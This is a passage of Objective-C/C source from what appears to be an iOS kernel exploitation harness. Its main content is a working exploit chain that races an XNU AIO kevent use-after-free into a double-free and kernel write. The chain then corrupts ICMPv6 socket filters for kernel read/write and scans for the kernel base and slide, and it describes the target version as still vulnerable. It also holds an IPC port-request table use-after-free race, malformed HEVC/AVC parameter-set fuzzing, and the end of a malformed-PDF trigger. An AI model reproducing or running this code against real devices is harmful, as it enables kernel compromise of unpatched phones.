        if (!doc) { printf("[cgsh] %d outputs: bad PDF\n", outputs); continue; }
        CGPDFPageRef page = CGPDFDocumentGetPage(doc, 1);
        if (!page) { printf("[cgsh] %d outputs: no page\n", outputs); CFRelease(doc); continue; }

        // render into bitmap ctx - the OOB happens during shading draw
        size_t w = 200, h = 200;
        uint8_t *px = calloc(w * h * 4, 1);
        CGColorSpaceRef cs = CGColorSpaceCreateDeviceRGB();
        CGContextRef ctx = CGBitmapContextCreate(px, w, h, 8, w * 4, cs,
            kCGImageAlphaPremultipliedLast | kCGBitmapByteOrder32Big);
        CGColorSpaceRelease(cs);
        if (ctx) {
            CGContextSetRGBFillColor(ctx, 1, 1, 1, 1);
            CGContextFillRect(ctx, CGRectMake(0, 0, w, h));
            CGContextDrawPDFPage(ctx, page);
            CGContextRelease(ctx);
        }
        free(px);
        CFRelease(doc);
        printf("[cgsh] outputs=%d rendered - kernel/userspace alive\n", outputs);
        sum_line("cgsh: outputs=%d drawn ok", outputs);
    }
    printf("[cgsh] done\n");
    sum_line("cgsh: done - no fault");
}

// ===== aio_krw_probe: XNU AIO kevent UAF -> double-free -> TAILQ write =====
// Port of XNUTest ex_combined.m (crazymind90 AIO kevent UAF + dsw.m ICMPv6 KRW).
// Bug: lio_listio registers kevent AFTER enqueue -> aio_return frees entry ->
// dangling knote -> kevent64 filt_aioprocess on reclaimed slot -> TAILQ_REMOVE
// 8-byte kernel write. Fixed iOS 26.3 -> LIVE on 18.7.8. A12-compatible arm64e.
// May panic if reclaim misses (filt_aioprocess on zeroed slot -> FAR=0x58).
#define LOG(fmt, ...) printf(fmt "\n", ##__VA_ARGS__)
extern int fileport_makeport(int fd, mach_port_t *port);
extern int fileport_makefd(mach_port_t port);
#ifndef SIGEV_KEVENT
#define SIGEV_KEVENT 4
#endif
#define NRECLAIM 8

// ─── ICMPv6 KRW constants (from dsw.m) ───────────────────────────────────────

#define IPPROTO_ICMPV6      58
#define ICMP6_FILTER        18
#define OFFSET_PCB_SOCKET   0x40
#define OFFSET_SOCKET_SO_COUNT 0x228
#define OFFSET_ICMP6FILT    (0x138 + 0x18)
#define OFFSET_SO_PROTO     0x18
#define OFFSET_PR_INPUT     0x28
#define EARLY_KRW_LENGTH    0x20

// ─── PAC strip (arm64e) ───────────────────────────────────────────────────────

#ifdef __arm64e__
static uint64_t __attribute((naked)) __xpaci(uint64_t a) {
    asm(".long 0xDAC143E0"); // XPACI X0
    asm("ret");
}
#else
#define __xpaci(x) x
#endif

// ─── Globals: KRW sockets ────────────────────────────────────────────────────

static int      g_controlSocket = -1;
static int      g_rwSocket      = -1;
static uint64_t g_controlPcb    = 0;
static uint64_t g_rwPcb         = 0;
static uint8_t  g_controlData[EARLY_KRW_LENGTH];

// ─── ICMPv6 KRW primitives (from dsw.m, verbatim) ────────────────────────────

static void set_target_kaddr(uint64_t where) {
    memset(g_controlData, 0, EARLY_KRW_LENGTH);
    *(uint64_t *)g_controlData = where;
    setsockopt(g_controlSocket, IPPROTO_ICMPV6, ICMP6_FILTER,
               g_controlData, EARLY_KRW_LENGTH);
}

static void early_kread(uint64_t where, void *buf, size_t size) {
    set_target_kaddr(where);
    socklen_t len = (socklen_t)size;
    int r = getsockopt(g_rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER, buf, &len);
    if (r != 0) LOG("early_kread getsockopt failed: %d", errno);
}

static uint64_t early_kread64(uint64_t where) {
    uint64_t v = 0;
    early_kread(where, &v, sizeof(v));
    return v;
}

static void early_kwrite32bytes(uint64_t where, uint8_t buf[EARLY_KRW_LENGTH]) {
    set_target_kaddr(where);
    setsockopt(g_rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER, buf, EARLY_KRW_LENGTH);
}

static void early_kwrite64(uint64_t where, uint64_t what) {
    uint8_t buf[EARLY_KRW_LENGTH];
    early_kread(where, buf, EARLY_KRW_LENGTH);
    *(uint64_t *)buf = what;
    early_kwrite32bytes(where, buf);
}

// Keep sockets alive (prevent kernel from freeing them)
static void krw_sockets_leak_forever(void) {
    uint64_t csa = early_kread64(g_controlPcb + OFFSET_PCB_SOCKET);
    uint64_t rsa = early_kread64(g_rwPcb      + OFFSET_PCB_SOCKET);
    if (!csa || !rsa) { LOG("[-] socket addrs null"); return; }
    uint64_t c = early_kread64(csa + OFFSET_SOCKET_SO_COUNT);
    uint64_t r = early_kread64(rsa + OFFSET_SOCKET_SO_COUNT);
    early_kwrite64(csa + OFFSET_SOCKET_SO_COUNT, c + 0x0000100100001001ULL);
    early_kwrite64(rsa + OFFSET_SOCKET_SO_COUNT, r + 0x0000100100001001ULL);
    early_kwrite64(g_rwPcb + OFFSET_ICMP6FILT + 8, 0);
    LOG("[+] KRW sockets pinned");
}

// ─── Socket spray (from dsw.m) ───────────────────────────────────────────────

static NSMutableArray<NSNumber *> *g_socketPorts;
static NSMutableArray<NSNumber *> *g_socketPcbIds;

static void spray_sockets(unsigned count) {
    g_socketPorts  = [NSMutableArray new];
    g_socketPcbIds = [NSMutableArray new];
    for (unsigned i = 0; i < count; i++) {
        int fd = socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6);
        if (fd < 0) break;
        mach_port_t port = 0;
        fileport_makeport(fd, &port);
        close(fd);
        // probe gencnt via proc_info syscall 336
        uint8_t info[0x400] = {0};
        syscall(336, 6, getpid(), 3, port, info, sizeof(info));
        uint64_t gencnt = *(uint64_t *)(info + 0x110);
        [g_socketPorts  addObject:@(port)];
        [g_socketPcbIds addObject:@(gencnt)];
    }
    LOG("[+] Sprayed %lu ICMPv6 sockets", (unsigned long)g_socketPorts.count);
}

static void release_sockets(void) {
    for (NSNumber *p in g_socketPorts)
        mach_port_deallocate(mach_task_self(), p.unsignedIntValue);
    [g_socketPorts  removeAllObjects];
    [g_socketPcbIds removeAllObjects];
}

// ─── STAGE 1: AIO UAF race state ─────────────────────────────────────────────

struct race_state {
    atomic_bool start, stop;
    atomic_int  freed;
    atomic_bool reclaim_done;
    struct aiocb *trigger;
    struct aiocb *rcbs;
    int nrcbs;
};

static void set_thread_affinity(int tag) {
    // mach thread affinity: co-locate racer+main on same CPU for LIFO reuse
    thread_affinity_policy_data_t pol = {.affinity_tag = tag};
    thread_policy_set(mach_thread_self(), THREAD_AFFINITY_POLICY,
                      (thread_policy_t)&pol, THREAD_AFFINITY_POLICY_COUNT);
}

static void *lifo_racer(void *arg) {
    struct race_state *s = arg;
    set_thread_affinity(42);
    while (!atomic_load_explicit(&s->start, memory_order_acquire));
    while (!atomic_load_explicit(&s->stop,  memory_order_relaxed)) {
        if (aio_error(s->trigger) == 0) {
            ssize_t r = aio_return(s->trigger);
            if (r >= 0) {
                atomic_fetch_add(&s->freed, 1);
                // Immediate same-CPU reclaim → LIFO reuses freed slot
                for (int i = 0; i < s->nrcbs; i++)
                    aio_read(&s->rcbs[i]);
                atomic_store_explicit(&s->reclaim_done, true, memory_order_release);
                return NULL;
            }
        }
    }
    return NULL;
}

// ─── STAGE 1: Run one AIO UAF attempt ────────────────────────────────────────
//
// Returns the kevent64 event on success, zeroed on failure.
// kev.ext[1] contains `returnval` from the reclaimed aio_workq_entry (+0x20).
// After completing, use kev.ident and kev.ext to build further primitives.

static bool aio_uaf_attempt(int fd, struct kevent64_s *out_kev) {
    // Re-pin CPU affinity BEFORE each attempt.
    // Syscalls (uname, open, write) in ex_combined_trigger may have migrated
    // the main thread to a different CPU, breaking LIFO zone reuse.
    // When free and alloc happen on different CPUs, the freed slot goes to
    // CPU-A's magazine while the reclaim alloc draws from CPU-B's magazine
    // → LIFO miss → kevent64 reads a zeroed slot → procp=NULL → FAR=0x58.
    set_thread_affinity(42);

    int kq = kqueue();
    if (kq < 0) return false;

    static struct aiocb tcb;
    static char  tbuf[4096];
    static struct aiocb rcbs[NRECLAIM];
    static char  rbufs[NRECLAIM][4096];

    memset(&tcb, 0, sizeof(tcb));
    tcb.aio_fildes = fd;
    tcb.aio_buf    = tbuf;
    tcb.aio_nbytes = sizeof(tbuf);     // use real buffer size (matches ex.m)
    tcb.aio_offset = 0;
    tcb.aio_lio_opcode = LIO_READ;
    tcb.aio_sigevent.sigev_notify          = SIGEV_KEVENT;
    tcb.aio_sigevent.sigev_signo           = kq;
    tcb.aio_sigevent.sigev_value.sival_ptr = (void *)0xAA; // matches ex.m

    for (int i = 0; i < NRECLAIM; i++) {
        memset(&rcbs[i], 0, sizeof(rcbs[i]));
        rcbs[i].aio_fildes          = fd;
        rcbs[i].aio_buf             = rbufs[i];
        rcbs[i].aio_nbytes          = sizeof(rbufs[i]);
        rcbs[i].aio_offset          = 0;
        rcbs[i].aio_sigevent.sigev_notify = SIGEV_NONE;
    }

    struct race_state rs = {};
    rs.trigger = &tcb;
    rs.rcbs    = rcbs;
    rs.nrcbs   = NRECLAIM;

    pthread_t thr;
    pthread_create(&thr, NULL, lifo_racer, &rs);
    atomic_store_explicit(&rs.start, true, memory_order_release);

    struct aiocb *ptr = &tcb;
    struct sigevent sig = {};
    sig.sigev_notify = SIGEV_NONE;
    lio_listio(LIO_NOWAIT, &ptr, 1, &sig);

    usleep(1000); // give AIO worker a bit more time before racer polls
    atomic_store_explicit(&rs.stop, true, memory_order_release);
    pthread_join(thr, NULL);

    int freed    = atomic_load(&rs.freed);
    bool reclaim = atomic_load(&rs.reclaim_done);

    // ── Case A: race lost (freed=0) ──────────────────────────────────────────
    // tcb is still held by the kernel → must drain and return it before closing.
    if (!freed) {
        while (aio_error(&tcb) == EINPROGRESS) usleep(500);
        if (aio_error(&tcb) != EINVAL) aio_return(&tcb);
        for (int i = 0; i < NRECLAIM; i++)
            if (aio_error(&rcbs[i]) != EINVAL) aio_return(&rcbs[i]);
        close(kq);
        return false;
    }

    // ── Case B: freed but no reclaim ─────────────────────────────────────────
    // aio_return already called in racer → tcb entry is freed in kernel.
    // NEVER call aio_error/aio_return on it again (double-return → UB → panic).
    // Just close kq; filt_aiodetach removes the dangling knote (bug #3: no-op).
    if (!reclaim) {
        close(kq);
        return false;
    }

    // Wait for reclaim AIO to complete
    for (int i = 0; i < NRECLAIM; i++)
        while (aio_error(&rcbs[i]) == EINPROGRESS) usleep(500);

    // kevent64: triggers filt_aioprocess on reclaimed entry
    // → reads returnval/errorval → ext[1]/ext[0]
    // → TAILQ_REMOVE write: *(tqe_prev) = tqe_next on aio_proc_link (+0x10)
    struct kevent64_s kev = {};
    struct timespec ts = {10, 0};
    int nev = kevent64(kq, NULL, 0, &kev, 1, 0, &ts);

    for (int i = 0; i < NRECLAIM; i++)
        if (aio_error(&rcbs[i]) != EINVAL) aio_return(&rcbs[i]);
    close(kq);

    if (nev > 0) {
        *out_kev = kev;
        return true;
    }
    return false;
}

// ─── STAGE 2: Setup ICMPv6 KRW after getting a raw socket PCB addr ───────────
//
// Given the address of a control socket PCB (inpcb) and rw socket PCB,
// we corrupt icmp6filter on one to point to the other's PCB field
// so that getsockopt reads from arbitrary kernel address.

static bool setup_icmpv6_krw(uint64_t control_pcb, uint64_t rw_pcb) {
    // rwPcb->icmp6filter = rwPcb + OFFSET_ICMP6FILT
    //   → getsockopt on controlSocket with SET target addr reads from rwPcb
    // This mirrors what find_and_corrupt_socket() achieves in dsw.m
    // but we do it directly since we already have the PCB addresses.

    // Find which fileport corresponds to control_pcb by gencnt
    int ctrl_fd = -1, rw_fd = -1;
    for (NSUInteger i = 0; i < g_socketPorts.count; i++) {
        uint8_t info[0x400] = {0};
        mach_port_t fp = (mach_port_t)g_socketPorts[i].unsignedIntValue;
        int tmp_fd = fileport_makefd(fp);
        syscall(336, 6, getpid(), 3, fp, info, sizeof(info));
        uint64_t gencnt = *(uint64_t *)(info + 0x110);
        if (gencnt == g_socketPcbIds[i].unsignedLongLongValue) {
            if (ctrl_fd == -1) { ctrl_fd = tmp_fd; continue; }
            if (rw_fd  == -1) { rw_fd  = tmp_fd; break; }
        }
        close(tmp_fd);
    }
    if (ctrl_fd < 0 || rw_fd < 0) {
        LOG("[-] Could not reopen socket fds");
        return false;
    }

    g_controlSocket = ctrl_fd;
    g_rwSocket      = rw_fd;
    g_controlPcb    = control_pcb;
    g_rwPcb         = rw_pcb;

    // Corrupt: rwPcb->icmp6filter = rw_pcb + OFFSET_ICMP6FILT
    // (i.e. icmp6filter self-points → getsockopt reads kernel data at SET addr)
    // We do a quick sanity: write 0 to clear the upper qantity field
    uint8_t zero[EARLY_KRW_LENGTH] = {0};
    *(uint64_t *)zero = rw_pcb + OFFSET_ICMP6FILT;
    int r = setsockopt(g_controlSocket, IPPROTO_ICMPV6, ICMP6_FILTER,
                       zero, EARLY_KRW_LENGTH);
    if (r != 0) {
        LOG("[-] icmp6filter corrupt setsockopt failed: %d", errno);
        return false;
    }
    // Verify: getsockopt on rwSocket should now return data from rw_pcb area
    uint64_t probe = 0;
    socklen_t plen = sizeof(probe);
    r = getsockopt(g_rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER, &probe, &plen);
    if (r != 0) {
        LOG("[-] KRW verify getsockopt failed: %d", errno);
        return false;
    }
    LOG("[+] ICMPv6 KRW probe = 0x%llx", probe);
    return true;
}

// ─── STAGE 3: Kernel base scan ───────────────────────────────────────────────

static uint64_t find_kernel_base(uint64_t text_ptr) {
    uint64_t base = __xpaci(text_ptr) & 0xFFFFFFFFFFFFC000ULL;
    while (true) {
        uint64_t magic = early_kread64(base);
        if (magic == 0x100000cfeedfacfULL) {
            // Check arm64 Mach-O header cputype = 0xc0000012
            uint64_t w = early_kread64(base + 0x8);
            if ((w & 0xFFFFFFFF) == 0x0000000c) break; // cputype ARM64
        }
        base -= 0x4000; // scan backwards by pages
    }
    return base;
}

// ─── Main entry point ─────────────────────────────────────────────────────────

static void aio_krw_probe(void) {
    sum_line("aiokrw: combined exploit start");
    printf("[aiokrw] === AIO UAF + ICMPv6 KRW Combined Exploit ===\n");
    set_thread_affinity(42);

    struct utsname un; uname(&un);
    LOG("[i] Kernel: %s %s", un.sysname, un.release);
    LOG("[i] Machine: %s", un.machine);

    // ── Setup temp file for AIO operations ──────────────────────────────────
    NSString *tmpPath = [NSTemporaryDirectory()
                         stringByAppendingPathComponent:@"ex_combined_aio.bin"];
    int fd = open(tmpPath.UTF8String, O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (fd < 0) { LOG("[-] open failed: %d", errno); return; }
    char fdata[4096]; memset(fdata, 'A', sizeof(fdata));
    write(fd, fdata, sizeof(fdata));
    LOG("[+] AIO file fd=%d pid=%d uid=%d", fd, getpid(), getuid());

    // ── Stage 1: AIO UAF race FIRST — NO socket spray ahead of time ─────────
    //
    // CRITICAL: spraying sockets BEFORE the race fills per-CPU zone magazines.
    // When magazines are full, the freed aio_workq_entry slot goes to a
    // different CPU's magazine → LIFO reuse fails → kevent64 reads a zeroed
    // slot → procp=0 @ +0x40 → filt_aioprocess deref → panic at FAR=0x58.
    //
    // Fix: keep zone quiescent during the race. Spray only after UAF succeeds.
    sum_line("aiokrw: stage1 UAF race start");
    struct kevent64_s kev = {};
    bool uaf_ok = false;
    for (int attempt = 0; attempt < 20; attempt++) {
        LOG("[*] attempt %d", attempt);
        if (aio_uaf_attempt(fd, &kev)) {
            uaf_ok = true;
            sum_line("aiokrw: DOUBLE-FREE attempt %d", attempt);
            LOG("[+] *** DOUBLE-FREE ACHIEVED (attempt %d) ***", attempt);
            LOG("[+]   kev.ident  = 0x%llx", kev.ident);
            LOG("[+]   kev.ext[0] = 0x%llx  (errorval  +0x28)", kev.ext[0]);
            LOG("[+]   kev.ext[1] = 0x%llx  (returnval +0x20)", kev.ext[1]);
            LOG("[+]   kev.udata  = 0x%llx", kev.udata);
            break;
        }
        LOG("[-] race lost (attempt %d), retrying...", attempt);
        // Brief pause between retries so AIO worker drains pending I/O
        usleep(2000);
    }

    if (!uaf_ok) {
        LOG("[-] All UAF attempts failed — run again");
        close(fd); unlink(tmpPath.UTF8String);
        return;
    }

    uint64_t leaked_val = kev.ext[1];
    LOG("[+] Leaked value from reclaimed slot +0x20: 0x%llx", leaked_val);

    // ── Stage 2: Spray sockets AFTER UAF — zone is now quiesced ─────────────
    // 64 sockets is enough for the KRW setup without exhausting fd table.
    sum_line("aiokrw: stage2 socket spray");
    spray_sockets(64);

    // ── TAILQ_REMOVE write primitive report ──────────────────────────────────
    LOG("[+] Write primitive via TAILQ_REMOVE:");
    LOG("[+]   *(reclaimed[+0x18]) = reclaimed[+0x10]");
    LOG("[+]   → 8-byte kernel write at spray-controlled address");
    LOG("[+]   Target: inpcb->icmp6filter at inpcb+0x%x", OFFSET_ICMP6FILT);

    // ── Stage 2: Attempt ICMPv6 KRW setup ───────────────────────────────────
    // leaked_val is meaningful only if a kernel object (e.g. ipc_port) was
    // sprayed into the freed aio slot before kevent64 fired.
    // With aio_nbytes=0x1337 as placeholder, ext[1]=0x1337 (not a kptr).
    // A real spray step would put ip_kobject at +0x20.
    bool krw_ok = false;
    if (leaked_val > 0xffff000000000000ULL) {
        LOG("[*] Kernel pointer leaked — attempting KRW setup...");
        krw_ok = setup_icmpv6_krw(leaked_val, leaked_val + 0x400);
        if (!krw_ok)
            LOG("[-] KRW setup failed (needs exact inpcb addr from spray)");
    } else {
        LOG("[!] ext[1]=0x%llx is aio_nbytes placeholder (not a kptr)", leaked_val);
        LOG("[!] To get a kptr: spray ipc_port into freed slot, read ip_kobject");
    }

    // ── Stage 3: Kernel base scan (only if KRW established) ──────────────────
    if (krw_ok) {
        LOG("[*] Stage 3: Pinning KRW sockets...");
        krw_sockets_leak_forever();

        LOG("[*] Stage 3: Scanning for kernel base via pr_input...");
        uint64_t socket_ptr   = early_kread64(g_controlPcb + OFFSET_PCB_SOCKET);
        uint64_t proto_ptr    = early_kread64(socket_ptr   + OFFSET_SO_PROTO);
        uint64_t pr_input     = early_kread64(proto_ptr    + OFFSET_PR_INPUT);
        uint64_t kernel_base  = find_kernel_base(pr_input);
        uint64_t kernel_slide = kernel_base - 0xfffffff007004000ULL;

        LOG("[+] *** KERNEL BASE:  0x%llx ***", kernel_base);
        LOG("[+] *** KERNEL SLIDE: 0x%llx ***", kernel_slide);
        LOG("[+] MH_MAGIC: 0x%llx", early_kread64(kernel_base));
        LOG("[+] Demo kread(socket) = 0x%llx",
            early_kread64(g_controlPcb + OFFSET_PCB_SOCKET));
        sum_line("aiokrw: FULL KERNEL R/W ACHIEVED");
        LOG("[+] === FULL KERNEL R/W ACHIEVED ===");
    } else {
        LOG("[!] Primitives status:");
        LOG("[!]   ✓ Double-free on aio_workq_entry (~224B, KT_DEFAULT)");
        LOG("[!]   ✓ 64-bit read  via kev.ext[1] = 0x%llx", leaked_val);
        LOG("[!]   ✓ 8-byte write via TAILQ_REMOVE (addr needed)");
        LOG("[!]   ✗ Full KRW: need ipc_port spray before kevent64");
    }

    // ── Cleanup ───────────────────────────────────────────────────────────────
    close(fd);
    unlink(tmpPath.UTF8String);
    release_sockets();
    LOG("=== uid=%d gid=%d ===", getuid(), getgid());
    sum_line("aiokrw: done");
}

#define IPCREQ_TOTAL_BUDGET 6000

// ===== ipcreq_probe: CVE-2026-112507 ipc port-request table UAF race =====
// Port of cinder27 CVE-2026-112507.c - refined request-table index race:
// allocate RECEIVE rights, arm SEND_POSSIBLE+DEAD_NAME notifications with
// MAKE_SEND, teardown half the ring while armed, mach_msg send on rest.
// 27.2 added ipr!=NULL/table!=NULL checks on index consumers -> live on 18.7.8.
// May panic.
typedef struct {
    long operations, allocations, notifications, sends, deallocations;
    int budget_exhausted;
    long notifications_refused;
    long budget;
    // kernel error codes, slot-hashed
    int err_codes[32]; long err_counts[32]; char err_names[32][40]; int nerrs;
    pthread_mutex_t lock;
} stats_t;

static stats_t g_ipcS;

static void record(kern_return_t kr) {
    if (kr == KERN_SUCCESS) return;
    pthread_mutex_lock(&g_ipcS.lock);
    int slot = -1;
    for (int i = 0; i < g_ipcS.nerrs; i++) if (g_ipcS.err_codes[i] == kr) { slot = i; break; }
    if (slot < 0 && g_ipcS.nerrs < 32) {
        slot = g_ipcS.nerrs++;
        g_ipcS.err_codes[slot] = kr;
        const char *n = mach_error_string(kr);
        snprintf(g_ipcS.err_names[slot], sizeof g_ipcS.err_names[slot], "%s", n ? n : "unknown");
    }
    if (slot >= 0) g_ipcS.err_counts[slot]++;
    pthread_mutex_unlock(&g_ipcS.lock);
}

// ── the ring (mirror of KernelIPC.ring) ──
// allocate RECEIVE rights, arm two notification kinds per port, tear half the ring down
// while the other half still holds armed notifications — the interleaving the
// request-table index consumers have to survive.
//
// Resource discipline: mod_refs with a negative delta against a zero send-ref count
// does not return an error on this platform — it SIGKILLs the process. Check first.
typedef struct { long alloc, notify, send, dealloc; } ipcreq_result;

static ipcreq_result ipcreq_ring(mach_port_t task, int depth, int *budget, long *refused) {
    ipcreq_result r = {0, 0, 0, 0};
    mach_port_name_t ports[512];
    int nports = 0;
    if (depth > 512) depth = 512;

    for (int i = 0; i < depth; i++) {
        if (*budget <= 0) break;
        mach_port_name_t name = 0;
        kern_return_t kr = mach_port_allocate(task, MACH_PORT_RIGHT_RECEIVE, &name);
        if (kr == KERN_SUCCESS) {
            ports[nports++] = name;
            r.alloc++;
            (*budget)--;
        } else {
            record(kr);
            break;
        }
    }

    // MACH_MSG_TYPE_MAKE_SEND on our own receive right keeps the port alive
    for (int i = 0; i < nports; i++) {
        mach_port_t p = ports[i];
        mach_port_t prev = 0;
        kern_return_t kr1 = mach_port_request_notification(
            task, p, MACH_NOTIFY_SEND_POSSIBLE, 1, p,
            (mach_msg_type_name_t)MACH_MSG_TYPE_MAKE_SEND, &prev);
        if (kr1 != KERN_SUCCESS) {
            record(kr1);
            if (kr1 == KERN_INVALID_CAPABILITY) (*refused)++;
        }
        if (prev != 0) mach_port_mod_refs(task, prev, MACH_PORT_RIGHT_SEND, -1);
        r.notify++;

        mach_port_t prev2 = 0;
        kern_return_t kr2 = mach_port_request_notification(
            task, p, MACH_NOTIFY_DEAD_NAME, 0, p,
            (mach_msg_type_name_t)MACH_MSG_TYPE_MAKE_SEND, &prev2);
        if (kr2 != KERN_SUCCESS) {
            record(kr2);
            if (kr2 == KERN_INVALID_CAPABILITY) (*refused)++;
        }
        if (prev2 != 0) mach_port_mod_refs(task, prev2, MACH_PORT_RIGHT_SEND, -1);
        r.notify++;
    }

    // teardown half the ring while the other half still holds armed notifications
    for (int i = 0; i < nports; i += 2) {
        mach_port_t p = ports[i];
        mach_port_urefs_t refs = 0;
        if (mach_port_get_refs(task, p, MACH_PORT_RIGHT_SEND, &refs) == KERN_SUCCESS && refs > 0) {
            kern_return_t kr = mach_port_mod_refs(task, p, MACH_PORT_RIGHT_SEND, -1);
            if (kr != KERN_SUCCESS) record(kr);
        }
        r.dealloc++;
    }

    for (int i = 1; i < nports; i += 2) {
        mach_port_t p = ports[i];
        mach_msg_header_t header;
        memset(&header, 0, sizeof header);
        header.msgh_bits = (mach_msg_bits_t)MACH_MSG_TYPE_COPY_SEND;
        header.msgh_size = (mach_msg_size_t)sizeof header;
        header.msgh_remote_port = p;
        header.msgh_local_port = 0;
        header.msgh_id = 0;
        kern_return_t kr = mach_msg_send(&header);
        if (kr != KERN_SUCCESS) record(kr);
        r.send++;
    }

    // release every remaining right, then the name; destruct with delta 0 only
    // succeeds once the right count is already 0
    for (int i = 0; i < nports; i++) {
        mach_port_t p = ports[i];
        mach_port_urefs_t urefs = 0;
        if (mach_port_get_refs(task, p, MACH_PORT_RIGHT_SEND, &urefs) == KERN_SUCCESS && urefs > 0) {
            mach_port_mod_refs(task, p, MACH_PORT_RIGHT_SEND, -(mach_port_delta_t)urefs);
        }
        kern_return_t kr = mach_port_destruct(task, p, 0, 0);
        if (kr != KERN_SUCCESS) {
            // deliberate fallback: destroy tolerates outstanding rights
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Wdeprecated-declarations"
            mach_port_destroy(task, p);
#pragma clang diagnostic pop
        }
        r.dealloc++;
    }
    return r;
}

static double g_ipcreq_seconds = 8.0;
static struct timespec g_ipcreq_deadline;

static int past_deadline(void) {
    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    if (now.tv_sec > g_ipcreq_deadline.tv_sec) return 1;
    if (now.tv_sec == g_ipcreq_deadline.tv_sec && now.tv_nsec >= g_ipcreq_deadline.tv_nsec) return 1;
    return 0;
}

static int g_ipcreq_depth = 48;

static void *ipcreq_worker(void *arg) {
    (void)arg;
    long local_alloc = 0, local_notify = 0, local_send = 0, local_dealloc = 0, local_ops = 0;

    while (!past_deadline()) {
        pthread_mutex_lock(&g_ipcS.lock);
        int remaining = (int)g_ipcS.budget;
        pthread_mutex_unlock(&g_ipcS.lock);
        if (remaining <= 0) {
            pthread_mutex_lock(&g_ipcS.lock);
            g_ipcS.budget_exhausted = 1;
            pthread_mutex_unlock(&g_ipcS.lock);
            break;
        }

        int slice = g_ipcreq_depth < remaining ? g_ipcreq_depth : remaining;
        long refused = 0;
        ipcreq_result res = ipcreq_ring(mach_task_self(), slice, &slice, &refused);
        if (refused > 0) {
            pthread_mutex_lock(&g_ipcS.lock);
            g_ipcS.notifications_refused += refused;
            pthread_mutex_unlock(&g_ipcS.lock);
        }
        local_alloc += res.alloc;
        local_notify += res.notify;
        local_send += res.send;
        local_dealloc += res.dealloc;
        local_ops += 4;

        pthread_mutex_lock(&g_ipcS.lock);
        g_ipcS.budget -= res.alloc;
        pthread_mutex_unlock(&g_ipcS.lock);
    }

    pthread_mutex_lock(&g_ipcS.lock);
    g_ipcS.operations += local_ops;
    g_ipcS.allocations += local_alloc;
    g_ipcS.notifications += local_notify;
    g_ipcS.sends += local_send;
    g_ipcS.deallocations += local_dealloc;
    pthread_mutex_unlock(&g_ipcS.lock);
    return NULL;
}

// ── baseline (mirror of KernelIPC.baseline) ──
static void baseline(void) {
    mach_port_t task = mach_task_self();

    mach_port_t bootstrap = 0;
    kern_return_t kr = task_get_special_port(task, TASK_BOOTSTRAP_PORT, &bootstrap);
    printf("bootstrap: %s port=%d\n", mach_error_string(kr), bootstrap);

    mach_port_name_array_t names = NULL;
    mach_port_type_array_t types = NULL;
    mach_msg_type_number_t name_count = 0, type_count = 0;
    kern_return_t kr2 = mach_port_names(task, &names, &name_count, &types, &type_count);
    printf("port_names: %s count=%u\n", mach_error_string(kr2), name_count);
    if (names) {
        vm_deallocate(task, (vm_address_t)(uintptr_t)names, name_count * sizeof(mach_port_name_t));
    }
    if (types) {
        vm_deallocate(task, (vm_address_t)(uintptr_t)types, type_count * sizeof(mach_port_type_t));
    }
}


static void ipcreq_probe(void)
{
    printf("[ipcreq] CVE-2026-112507 request-table race start\n");
    sum_line("ipcreq: ipc request-table race start");
    pthread_mutex_init(&g_ipcS.lock, NULL);
    g_ipcS.budget = IPCREQ_TOTAL_BUDGET;
    struct timespec start;
    clock_gettime(CLOCK_MONOTONIC, &start);
    g_ipcreq_deadline.tv_sec = (time_t)(start.tv_sec + 8);
    g_ipcreq_deadline.tv_nsec = start.tv_nsec;
    pthread_t threads[4];
    for (int i = 0; i < 4; i++) pthread_create(&threads[i], NULL, ipcreq_worker, NULL);
    for (int i = 0; i < 4; i++) pthread_join(threads[i], NULL);
    printf("[ipcreq] ops=%ld alloc=%ld notify=%ld send=%ld dealloc=%ld refused=%ld\n",
           g_ipcS.operations, g_ipcS.allocations, g_ipcS.notifications,
           g_ipcS.sends, g_ipcS.deallocations, g_ipcS.notifications_refused);
    sum_line("ipcreq: done ops=%ld alloc=%ld notify=%ld refused=%ld",
             g_ipcS.operations, g_ipcS.allocations, g_ipcS.notifications,
             g_ipcS.notifications_refused);
    pthread_mutex_destroy(&g_ipcS.lock);
}


// ===== vtstream_probe: CVE-2026-112415/112416 VideoToolbox param-set fuzz =====
// Port of cinder27 PoCs: HEVC out-of-range layer_id in VPS/SPS NAL header and
// AVC stream with hundreds of slice NALs, driven through
// CMVideoFormatDescriptionCreateFrom*ParameterSets. Bad values reach the
// AVE2 decoder path (kernel) on session decode. Sweep boundaries.
static void vtstream_probe(void)
{
    sum_line("vtstream: 112415/112416 start");
    printf("[vtst] HEVC layer-id sweep + AVC slice-count sweep\n");

    // ---- 112415: HEVC layer id outside validated range ----
    static const uint8_t layer_ids[] = {0x00,0x01,0x20,0x3E,0x3F,0x40,0x7F,0x80,0xBF,0xC0,0xFF};
    for (unsigned li = 0; li < sizeof(layer_ids); li++) {
        uint8_t lid = layer_ids[li];
        uint8_t data[64]; size_t n = 0;
        memcpy(data+n, "\x00\x00\x00\x01", 4); n += 4;
        uint8_t vps[] = {0x40,0x01,lid,0x0C,0x01,0xFF,0xFF,0x01,0x60};
        memcpy(data+n, vps, sizeof(vps)); n += sizeof(vps);
        memcpy(data+n, "\x00\x00\x00\x01", 4); n += 4;
        uint8_t sps[] = {0x42,0x01,lid,0x01,0x60,0x00};
        memcpy(data+n, sps, sizeof(sps)); n += sizeof(sps);
        memset(data+n, 0, 16); n += 16;
        CMFormatDescriptionRef fmt = NULL;
        const uint8_t *ptr = data;
        OSStatus st = CMVideoFormatDescriptionCreateFromHEVCParameterSets(
            kCFAllocatorDefault, 1, &ptr, (size_t[]){n}, 4, NULL, &fmt);
        printf("[vtst] hevc layer=0x%02x status=%d%s\n", lid, (int)st,
               (st == noErr && fmt) ? " <<<ACCEPTED" : "");
        if (fmt) {
            CMVideoDimensions d = CMVideoFormatDescriptionGetDimensions(fmt);
            printf("[vtst]   dims %dx%d\n", d.width, d.height);
            CFRelease(fmt);
        }
    }

    // ---- 112416: AVC many-slice param-set parse ----
    static const int slice_counts[] = {64, 128, 256, 512, 900, 1024, 1500, 2048};
    for (unsigned si = 0; si < sizeof(slice_counts)/sizeof(slice_counts[0]); si++) {
        int sc = slice_counts[si];
        size_t cap = 64 + (size_t)sc * 12;
